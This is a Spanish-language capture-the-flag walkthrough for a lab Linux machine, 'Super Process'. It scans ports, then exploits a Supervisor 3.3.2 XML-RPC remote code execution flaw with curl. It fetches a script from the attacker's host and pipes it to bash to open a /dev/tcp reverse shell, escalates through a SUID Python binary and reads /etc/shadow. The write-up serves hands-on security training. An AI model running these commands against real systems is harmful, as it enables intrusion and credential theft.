# Máquina Super Process

#### OS: Linux
#### Tier: Warmup
#### IP de ejemplo: 172.20.1.198

## Reconocimiento
comenzamos realizando un escaneo de puertos por tcp con `nmap`:
```
sudo nmap -sS -p- --open --min-rate 5000 -vvv -Pn -n 172.20.1.198
```
```
PORT     STATE SERVICE    REASON
22/tcp   open  ssh        syn-ack ttl 63
9001/tcp open  tor-orport syn-ack ttl 63
```
> P1: Which port(s) are open?

dos puertos abiertos: 22/SSH y 9001, posiblemente alojando una web. 
Vamos a lanzar los scripts básicos de nmap con el argumento -sC y tratemos de detectar la versión para cada servicio con -sV 
```
nmap -sCV -p22,9001 -T4 172.20.1.198
```
```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey: 
|   3072 0c:6c:35:1f:fe:53:de:2d:ef:0c:e1:a5:6c:64:07:6d (RSA)
|   256 ec:23:0e:f9:7d:54:e8:50:16:77:12:5c:0e:4f:4b:a0 (ECDSA)
|_  256 f2:cb:29:15:12:ae:8a:6d:e6:34:f6:86:3c:2b:fb:4b (ED25519)
9001/tcp open  http    Medusa httpd 1.12 (Supervisor process manager)
|_http-title: Supervisor Status
|_http-server-header: Medusa/1.12
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
se menciona el gestor de contenidos en uso: Medusa 1.12
sin embargo no tiene entradas en searchsploit
```
❯ searchsploit medusa 1.12
Exploits: No Results
Shellcodes: No Results
Papers: No Results
❯ searchsploit medusa
Exploits: No Results
Shellcodes: No Results
Papers: No Results
```
entremos a la web 

![imagen](assets/process-front.png)

en la parte de abajo vemos otro servicio y versión: `Supervisor 3.3.2`

y este sí arroja una entrada en searchsploit
```
❯ searchsploit Supervisor 3.3.2
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
 Exploit Title                                                                                                                                                                   |  Path
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
Supervisor 3.0a1 < 3.3.2 - XML-RPC (Authenticated) Remote Code Execution (Metasploit)                                                                                            | linux/remote/42779.rb
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
```

## Initial Infiltration

podemos explotarlo usando metasploit o manualmente, busquémoslo online

![imagen](assets/process-2.png)

> P2: What is the CVE code of the vulnerability found in the web application?

![imagen](assets/process-poc.png)

vemos que el PoC es bastante simple, ejecutémoslo de forma manual. 
```
❯ curl -s -X POST http://172.20.1.198:9001/RPC2 -H 'Content-Type: application/x-www-form-urlencoded' -d '<?xml version="1.0"?>
<methodCall>
  <methodName>supervisor.supervisord.options.warnings.linecache.os.system</methodName>
  <params>
    <param><string>id</string></param>
  </params>
</methodCall>'
```

ya que no vemos output, vamos a comprobar que tenemos RCE haciendo un curl a nuestro equipo. Levantamos un servidor http en el puerto 8000
```
❯ python3 -m http.server
```
y ejecutamos un curl a un recurso inexistente

```
❯ curl -X POST http://172.20.1.198:9001/RPC2 \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d '<?xml version="1.0"?>
<methodCall>
  <methodName>supervisor.supervisord.options.warnings.linecache.os.system</methodName>
  <params>
    <param><string>curl http://10.8.139.66:8000/test</string></param>
  </params>
</methodCall>'
```
vemos una petición en el servidor http
```
❯ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
172.20.1.198 - - [11/Dec/2026 17:36:19] code 404, message File not found
172.20.1.198 - - [11/Dec/2026 17:36:19] "GET /test HTTP/1.1" 404 -
```
tenemos RCE. Ahora establezcamos una reverse shell, creando el siguiente archivo pwn.sh y pipeándolo con bash para que se ejecute

```
#!/bin/bash
bash -c 'bash -i >& /dev/tcp/TU_IP/8443 0>&1'
```
nos ponemos en escucha en el puerto, en este caso 8443, aunque puede ser cualquiera, y ejecutamos el curl
```
❯ curl -s -X POST http://172.20.1.198:9001/RPC2 -H 'Content-Type: application/x-www-form-urlencoded' -d '<?xml version="1.0"?>
<methodCall>
  <methodName>supervisor.supervisord.options.warnings.linecache.os.system</methodName>
  <params>
    <param><string>curl http://10.8.139.66:8000/pwn.sh | bash</string></param>
  </params>
</methodCall>'
```
```
❯ nc -lvnp 8443
Listening on 0.0.0.0 8443
Connection received on 172.20.1.198 32956
bash: cannot set terminal process group (394): Inappropriate ioctl for device
bash: no job control in this shell
nobody@debian:/$ whoami
whoami
```

> P3: Which user's permissions and authorizations does the vulnerable service work with?

estamos como `nobody` en la máquina. Estabilizamos la shell:
```
script /dev/null -c bash
Ctrl + z
❯ stty raw -echo;fg
reset xterm
Enter
```

parece que en esta máquina no hay sudo
```
nobody@debian:/$ sudo -l
bash: sudo: command not found
```
listemos privilegios SUID
```
nobody@debian:/$ find / -perm -4000 2>/dev/null
...
/usr/bin/python2.7
```
esa entrada no es normal, podemos usarla para escalar privilegios. GTFobins es perfecto para esto, buscamos la entrada de `Python SUID`

![imagen](assets/process-priv.png)

> P4: What is the name of the application with SUID permissions that we can use for privilege escalation?

```
nobody@debian:/$ python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
# id
uid=65534(nobody) gid=65534(nogroup) euid=0(root) groups=65534(nogroup)
```
vemos que el `effective uid` es 0, el de`root`. Tenemos control completo sobre la máquina.

> P5: What is the password hash value in /etc/shadow for the user "root"?

```
cat /etc/shadow
```
pegamos el hash, desde `$y$` hasta `:19643:0:99999:7:::` (sin incluir esto último)

```
root:$y$j9T$e8K<REDACTED>7C5
```

completamos todas las flags y conseguimos root; máquina Super Process completada.
